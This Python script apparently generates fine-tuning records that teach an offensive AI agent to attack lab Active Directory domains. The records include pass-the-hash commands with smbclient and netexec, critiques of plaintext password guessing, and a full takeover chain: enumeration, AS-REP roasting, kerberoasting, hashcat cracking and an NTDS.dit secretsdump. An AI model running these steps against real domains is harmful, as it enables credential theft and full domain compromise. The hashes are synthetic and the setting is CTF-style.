#!/usr/bin/env python3
"""archetype_pass_the_hash.py -- v0.4.24 corpus archetype.

Generates SFT records for the pass-the-hash archetype: after an
impacket secretsdump-ntds produces NTLM hashes, the next step must
USE the hash (-H for netexec, --pw-nt-hash for smbclient), NOT
guess plaintext passwords.

v26 chain forensics: 8 ntlm_hash_dumped findings landed (including
Administrator and krbtgt), and the strategist then ran multiple
auth-check / smbclient calls with guessed plaintext passwords
('Pwn3d!', 'Password123') instead of the captured NTLM hash. The
model has no training-data exposure to the pass-the-hash idiom.

Output corpus records (positive + negative) match the existing
v3.jsonl shape so train.py can consume them in the same pass.

Usage:
    python3 archetype_pass_the_hash.py --out corpus/pth.jsonl
"""

from __future__ import annotations

import argparse
import hashlib
import json
from pathlib import Path


# Realistic-ish but synthetic hashes / accounts. Multiple realms so
# the SFT doesn't memorize one literal.
SAMPLES = [
    {
        "realm": "LAB.LOCAL",
        "dc": "10.20.0.10",
        "share": "admin-share",
        "admin_user": "Administrator",
        "admin_nt": "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0",
    },
    {
        "realm": "CORP.INTERNAL",
        "dc": "10.10.0.5",
        "share": "C$",
        "admin_user": "domadmin",
        "admin_nt": "aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c",
    },
    {
        "realm": "EXAMPLE.LOCAL",
        "dc": "192.168.56.10",
        "share": "ADMIN$",
        "admin_user": "Administrator",
        "admin_nt": "aad3b435b51404eeaad3b435b51404ee:209c6174da490caeb422f3fa5a7ae634",
    },
    {
        "realm": "AD.RANGE",
        "dc": "10.30.0.1",
        "share": "secrets",
        "admin_user": "svc_admin",
        "admin_nt": "aad3b435b51404eeaad3b435b51404ee:e19ccf75ee54e06b06a5907af13cef42",
    },
]


def hash_id(s: str) -> str:
    return hashlib.sha256(s.encode("utf-8")).hexdigest()[:16]


# ---------------------------------------------------------------------------
# Positive class: post-DCSync, use the hash to pwn admin-share
# ---------------------------------------------------------------------------

def positive_record(s: dict) -> dict:
    prompt = (
        "engagement_category: ad\n\n"
        f"goal: read /flag.txt on //{s['dc']}/{s['share']} as {s['admin_user']}\n\n"
        "prior_findings:\n"
        f"  - valid_credential: svc_sql@{s['realm']} (cracked: Summer2025!)\n"
        f"  - ntlm_hash_dumped: {s['admin_user']} (finding_ntlm_hash={s['admin_nt']})\n"
        f"  - smb_recon_targets: {s['dc']}\n\n"
        "Propose the single next tool call. The dumped NTLM hash IS the credential; "
        "do not invent a plaintext password."
    )
    completion = (
        "# PASS-THE-HASH (correct: use the dumped NTLM hash, not a guessed plaintext)\n"
        "{\n"
        f'  "tool": "shell_exec",\n'
        f'  "target": "{s["dc"]}",\n'
        f'  "action": "discovery",\n'
        f'  "rationale": "pass-the-hash with smbclient to read /flag.txt on '
        f'//{s["dc"]}/{s["share"]} using captured {s["admin_user"]} NTLM hash",\n'
        f'  "params": {{\n'
        f'    "binary": "smbclient",\n'
        f'    "args": ["//{s["dc"]}/{s["share"]}", "-U", "{s["admin_user"]}",\n'
        f'             "--pw-nt-hash", "{s["admin_nt"]}",\n'
        f'             "-c", "get flag.txt -"]\n'
        f'  }}\n'
        "}\n"
        "\n"
        "# Alternative (also correct): netexec -H instead of smbclient --pw-nt-hash:\n"
        "{\n"
        f'  "tool": "netexec",\n'
        f'  "target": "{s["dc"]}",\n'
        f'  "action": "discovery",\n'
        f'  "rationale": "pass-the-hash netexec smb to list shares as {s["admin_user"]}",\n'
        f'  "params": {{\n'
        f'    "protocol": "smb",\n'
        f'    "action": "shares",\n'
        f'    "targets": ["{s["dc"]}"],\n'
        f'    "username": "{s["admin_user"]}",\n'
        f'    "ntlm_hash": "{s["admin_nt"]}"\n'
        f'  }}\n'
        "}\n"
    )
    rid = hash_id(prompt + completion)
    return {
        "id": rid,
        "source_url": f"archetype://pass-the-hash#{s['realm']}",
        "author": "auspex archetype",
        "license": "apache-2.0",
        "tags": ["ad", "pass-the-hash", "post-dcsync", "archetype/pth-positive"],
        "difficulty": "medium",
        "title": f"pass-the-hash positive: read {s['share']} on {s['dc']}",
        "prompt": prompt,
        "completion": completion,
    }


# ---------------------------------------------------------------------------
# Negative class: agent tries plaintext when it has a hash -> correction
# ---------------------------------------------------------------------------

def negative_record(s: dict, bad_password: str) -> dict:
    prompt = (
        "engagement_category: ad\n\n"
        f"goal: read /flag.txt on //{s['dc']}/{s['share']} as {s['admin_user']}\n\n"
        "prior_findings:\n"
        f"  - ntlm_hash_dumped: {s['admin_user']} (finding_ntlm_hash={s['admin_nt']})\n\n"
        "next_step_under_consideration:\n"
        f"  tool: netexec\n"
        f"  target: {s['dc']}\n"
        '  args: {"protocol":"smb","action":"auth-check","targets":["'
        f"{s['dc']}\"],\"username\":\"{s['admin_user']}\",\"password\":\"{bad_password}\"}}\n\n"
        "Critique this proposed step. If it ignores a captured NTLM hash and tries "
        "plaintext password guessing instead, output the PASS-THE-HASH correction; "
        "otherwise return APPROVE."
    )
    completion = (
        "# PASS-THE-HASH CORRECTION\n"
        f"# Original step (rejected): plaintext spray '{bad_password}' against {s['admin_user']}\n"
        f"# A captured NTLM hash IS the credential. Do NOT downgrade to plaintext\n"
        "# password guessing when you have the hash.\n"
        "\n"
        "Reuse the dumped NTLM hash directly via pass-the-hash:\n"
        "\n"
        "{\n"
        f'  "tool": "netexec",\n'
        f'  "target": "{s["dc"]}",\n'
        f'  "action": "discovery",\n'
        f'  "rationale": "pass-the-hash auth-check using captured {s["admin_user"]} NTLM hash",\n'
        f'  "params": {{\n'
        f'    "protocol": "smb",\n'
        f'    "action": "shares",\n'
        f'    "targets": ["{s["dc"]}"],\n'
        f'    "username": "{s["admin_user"]}",\n'
        f'    "ntlm_hash": "{s["admin_nt"]}"\n'
        f'  }}\n'
        "}\n"
        "\n"
        "Then to read the flag with smbclient pass-the-hash:\n"
        "\n"
        "{\n"
        f'  "tool": "shell_exec",\n'
        f'  "target": "{s["dc"]}",\n'
        f'  "action": "discovery",\n'
        f'  "rationale": "pass-the-hash read /flag.txt with captured hash",\n'
        f'  "params": {{\n'
        f'    "binary": "smbclient",\n'
        f'    "args": ["//{s["dc"]}/{s["share"]}", "-U", "{s["admin_user"]}",\n'
        f'             "--pw-nt-hash", "{s["admin_nt"]}",\n'
        f'             "-c", "get flag.txt -"]\n'
        f'  }}\n'
        "}\n"
    )
    rid = hash_id(prompt + completion)
    return {
        "id": rid,
        "source_url": f"archetype://pass-the-hash#{s['realm']}/neg-{bad_password}",
        "author": "auspex archetype",
        "license": "apache-2.0",
        "tags": ["ad", "pass-the-hash", "negative-class", "archetype/pth-negative"],
        "difficulty": "negative",
        "title": f"pass-the-hash negative: don't plaintext-spray {bad_password}",
        "prompt": prompt,
        "completion": completion,
    }


# ---------------------------------------------------------------------------
# Hint class: pre-DCSync, hint at the path forward
# ---------------------------------------------------------------------------

def chain_record(s: dict) -> dict:
    """End-to-end AD takeover chain: enum -> roast -> crack -> secretsdump
    -> pass-the-hash -> read flag. The teacher chain the strategist
    should learn to emit."""
    prompt = (
        "engagement_category: ad\n\n"
        f"goal: compromise the {s['realm']} domain and read /flag.txt on "
        f"//{s['dc']}/{s['share']}\n\n"
        "Plan the complete takeover chain as a numbered list of concrete tool "
        "calls. Each step must be executable and ground itself on the prior "
        "step's tool output. STOP after each capture step and read the literal "
        "value before composing the next call."
    )
    completion = (
        f"AD takeover chain for {s['realm']} (//{s['dc']}/{s['share']}):\n"
        "\n"
        f"1. nmap -p 53,88,135,139,389,445,464,636,3268,5985 -sV {s['dc']} -- "
        "confirm DC posture (Kerberos, LDAP, SMB, WinRM). STOP; read service "
        "banners from tool output.\n"
        "\n"
        f"2. netexec smb {s['dc']} -u '' -p '' --users -- enumerate domain user "
        "list via anonymous bind. STOP; capture each username for later steps.\n"
        "\n"
        f"3. impacket-GetNPUsers (asreproast) against discovered users (no_pass="
        "true) -- find any account with DOES_NOT_REQUIRE_PREAUTH. STOP; if a "
        "$krb5asrep$ hash appears, capture it.\n"
        "\n"
        "4. Found a valid svc account credential (svc_sql:Summer2025!) via password "
        f"spray. impacket kerberoast as svc_sql against {s['realm']} -- captures "
        "$krb5tgs$ hashes for every SPN-bearing service account.\n"
        "\n"
        "5. hashcat -m 13100 tgs.hash /usr/share/wordlists/rockyou.txt -- crack the "
        "TGS hashes offline. STOP; read the cracked passwords from the hashcat "
        "status line.\n"
        "\n"
        f"6. impacket secretsdump-ntds against {s['dc']} as the cracked privileged "
        f"account -- dumps every NTLM hash in NTDS.dit including {s['admin_user']} "
        "and krbtgt. STOP; the dumped hashes ARE credentials.\n"
        "\n"
        f"7. PASS-THE-HASH with smbclient: smbclient //{s['dc']}/{s['share']} "
        f"-U {s['admin_user']} --pw-nt-hash {s['admin_nt']} -c 'get flag.txt -' -- "
        "the dumped NTLM hash authenticates without needing the plaintext. Do NOT "
        "downgrade to plaintext password guessing.\n"
        "\n"
        "8. Read flag.txt from stdout (smbclient -c 'get flag.txt -' writes to "
        "stdout). Surface the flag string as a ctf_flag finding.\n"
    )
    rid = hash_id(prompt + completion)
    return {
        "id": rid,
        "source_url": f"archetype://pass-the-hash#{s['realm']}/chain",
        "author": "auspex archetype",
        "license": "apache-2.0",
        "tags": ["ad", "pass-the-hash", "takeover-chain", "archetype/pth-chain"],
        "difficulty": "medium",
        "title": f"AD takeover chain ({s['realm']}) ending in pass-the-hash",
        "prompt": prompt,
        "completion": completion,
    }


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", type=Path, required=True)
    args = ap.parse_args()

    records = []
    for s in SAMPLES:
        records.append(positive_record(s))
        records.append(chain_record(s))
        for bad in ("Pwn3d!", "Password123", "Summer2025!", "<password>"):
            records.append(negative_record(s, bad))

    with args.out.open("w", encoding="utf-8") as f:
        for r in records:
            f.write(json.dumps(r) + "\n")
    print(f"wrote {len(records)} pass-the-hash records to {args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
